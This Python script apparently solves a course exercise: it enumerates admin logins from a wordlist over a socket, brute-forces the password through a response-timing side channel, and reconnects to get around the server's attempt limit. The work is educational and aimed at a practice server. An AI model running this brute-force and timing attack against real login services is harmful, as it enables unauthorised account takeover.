# Stage 1
# The algorithm is the following:
#   1. Create a new socket.
#   2. Connect to a host and a port using the socket.
#   3. Send a message from the third command line argument to the host using the socket.
#   4. Receive the server’s response.
#   5. Print the server’s response.
#   6. Close the socket.

# Stage 2
# In this stage, you should write a program that:
#   1. Parses the command line and gets two arguments that are IP address and port.
#   2. Tries different passwords until it finds the correct one.
#   3. Prints the password it found.

# Stage 3:
# In this stage, you should write a program that:
#   1. Parses the command line and gets two arguments that are IP address and port.
#   2. Finds the correct password using the list of typical passwords.
#   3. Prints the password it found.

# Stage 4
# Your algorithm is the following:
#   1. Try all logins with any password.
#   2. When you find the login, try out every possible password of length 1.
#   3. When an exception occurs, you know that you found the first character of the password.
#   4. Use the found login and the found letter to find the second letter of the password.
#   5. Repeat until you receive the 'success' message.
#   6. Finally, your program should print the combination of login and password in JSON format.

# Stage 5:
# The server sends a 'wrong password' message if an exception occurs.
# Use the tine to get a response to distinguish between a real incorrect password
# and the exception that occurs on a partial initial match.
# Your algorithm is the following:
#   1. Try all logins with any password.
#   2. When you find the login, try out every possible password of length 1.
#   3. When a wrong password message takes a long time to come back, you know that you found the first character of the password.
#   4. Use the found login and the found letter to find the second letter of the password.
#   5. Repeat until you receive the 'success' message.
#   6. Finally, your program should print the combination of login and password in JSON format.


import datetime as dt
import json
import logging
import socket
import string
import sys

BUFFER_SIZE = 1024
MAX_PASSWORD_LENGTH = 10
NAMES_FILE = '../data/hyperskill_admin_names.txt'
LOG_FILE = './log.txt'
SYMBOL_SET = string.ascii_letters + string.digits
DUMMY_PASSWORD = 'foo'
LONG_RESPONSE_TIME = dt.timedelta(microseconds=50_000)  # 1/20 of a second, in microseconds

def reconnect(hostname, port, old_socket=None):
    if old_socket:
        old_socket.shutdown(socket.SHUT_RDWR)
        old_socket.close()

    new_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    new_socket.connect((hostname, port))
    return new_socket


def set_logger(file = './log.txt', level=logging.INFO, reset=False):
    mode = 'w' if reset else 'a'
    logging.basicConfig(filename=file, filemode=mode, level=level)


log_start_time = dt.datetime.now()
set_logger(file=LOG_FILE, level=logging.DEBUG, reset=True)
logger = logging.getLogger(__name__)
logger.info(f'Started logging at {log_start_time.strftime("%Y-%m-%d %H:%M:%S")}')

hostname = sys.argv[1]
port = int(sys.argv[2])
user_found = False
user_name = ''
request = { 'password': DUMMY_PASSWORD }

server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server_socket.connect((hostname, port))

# First, get the admin name

with open(NAMES_FILE, 'r') as f:
    while not user_found:
        user_name = f.readline(BUFFER_SIZE).strip()
        if user_name == '':
            break
        # Build JSON login request
        request['login'] = user_name
        logger.debug(request)
        # Guts of loop stay the same
        while True:
            server_socket.send(json.dumps(request).encode())
            response = json.loads(server_socket.recv(BUFFER_SIZE).decode())
            logger.debug(response)
            if response['result'] == 'Wrong password!':
                user_found = True
                break
            elif response['result'] == 'Too many attempts to connect!':
                server_socket = reconnect(hostname, port, server_socket)
                logger.debug('Reconnecting')
            else:
                break

if not user_found:
    print('No admin user found')
else:
    # Then reuse the password builder from stage 2
    password_found = False
    successful_password = None
    partial_password = ''
    password_length = 0
    while password_length <= MAX_PASSWORD_LENGTH and not password_found:
        password_length += 1
        have_next_partial = False
        while not password_found and not have_next_partial:
            for password_char in SYMBOL_SET:
                password = partial_password + password_char
                request['password'] = password
                logger.debug(request)
                while True:
                    encoded_request = json.dumps(request).encode()
                    send_time = dt.datetime.now()
                    server_socket.send(encoded_request)
                    encoded_response = server_socket.recv(BUFFER_SIZE)
                    recv_time = dt.datetime.now()
                    response = json.loads(encoded_response.decode())
                    delta_t = recv_time - send_time
                    logger.debug(f'Response time: {delta_t}')
                    logger.debug(response)
                    if response['result'] == 'Connection success!':
                        password_found = True
                        have_next_partial = True
                        successful_password = password
                        break
                    elif response['result'] == 'Too many attempts to connect!':
                        server_socket = reconnect(hostname, port, server_socket)
                        logger.debug('Reconnecting')
                        continue
                    elif response['result'] == 'Wrong password!':
                        if delta_t >= LONG_RESPONSE_TIME:
                            partial_password = password
                            have_next_partial = True
                        break
                    elif response['result'] == 'Bad request!':
                        raise Exception('Bad request!')
                    else:
                        raise Exception(f'Unknown response "{response['result']}"')

                if password_found or have_next_partial:
                    break

            break

    if password_found:
        json_request = json.dumps(request)
        print(json_request)
    else:
        print('Maximum brute force length exceeded')
